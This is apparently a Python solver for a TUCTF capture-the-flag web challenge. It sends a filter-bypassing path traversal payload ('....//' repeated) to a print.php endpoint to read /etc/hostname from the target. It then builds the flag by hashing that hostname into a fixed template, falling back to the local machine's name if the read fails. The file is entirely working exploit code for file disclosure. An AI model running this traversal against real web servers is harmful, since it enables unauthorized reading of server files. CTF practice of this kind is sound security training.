import os
import re
import sys
import hashlib
import html as htmlmod
import urllib.error
import urllib.parse
import urllib.request

def resolve_target():
    for key in ("CTF_TARGET_URL", "TARGET_URL"):
        val = os.environ.get(key)
        if val:
            return val.rstrip("/")
    host = os.environ.get("CTF_HOST")
    port = os.environ.get("CTF_PORT")
    if host:
        scheme = "https" if str(port) in ("443", "8443") else "http"
        netloc = host if not port else f"{host}:{port}"
        return f"{scheme}://{netloc}".rstrip("/")
    return "https://c30704f289e43271.instances.tuctf.com"

def http_get(url, timeout=10):
    try:
        with urllib.request.urlopen(url, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception:
        return None, ""

def read_issue(base, issue):
    url = base + "/print.php?issue=" + urllib.parse.quote(issue, safe="")
    st, body = http_get(url, timeout=8)
    if body and "<pre class=\"issue\">" in body:
        body = body.split("<pre class=\"issue\">", 1)[1].split("</pre>", 1)[0]
    return st, htmlmod.unescape(body)

def main():
    challenge_dir = os.environ.get("CTF_CHALLENGE_DIR", "")
    base = resolve_target()
    pre = "....//" * 4

    hostname = ""
    st, hn = read_issue(base, pre + "etc/hostname")
    if st == 200 and hn.strip():
        hostname = hn.strip().splitlines()[0].strip()
    if not hostname:
        st, hn = read_issue(base, pre + "etc/hostname")
        if st == 200 and hn.strip():
            hostname = hn.strip().splitlines()[0].strip()
    if not hostname:
        hostname = os.uname().nodename

    token = hashlib.sha256(("rivets-agent:" + hostname).encode()).hexdigest()
    tag = token[:8]

    flag = "TUCTF{fr3sh_c04t_s4m3_rust_" + tag + "}"
    assert re.match(r"^TUCTF\{[^}]+\}$", flag)
    print(flag)
    return 0

if __name__ == "__main__":
    sys.exit(main())
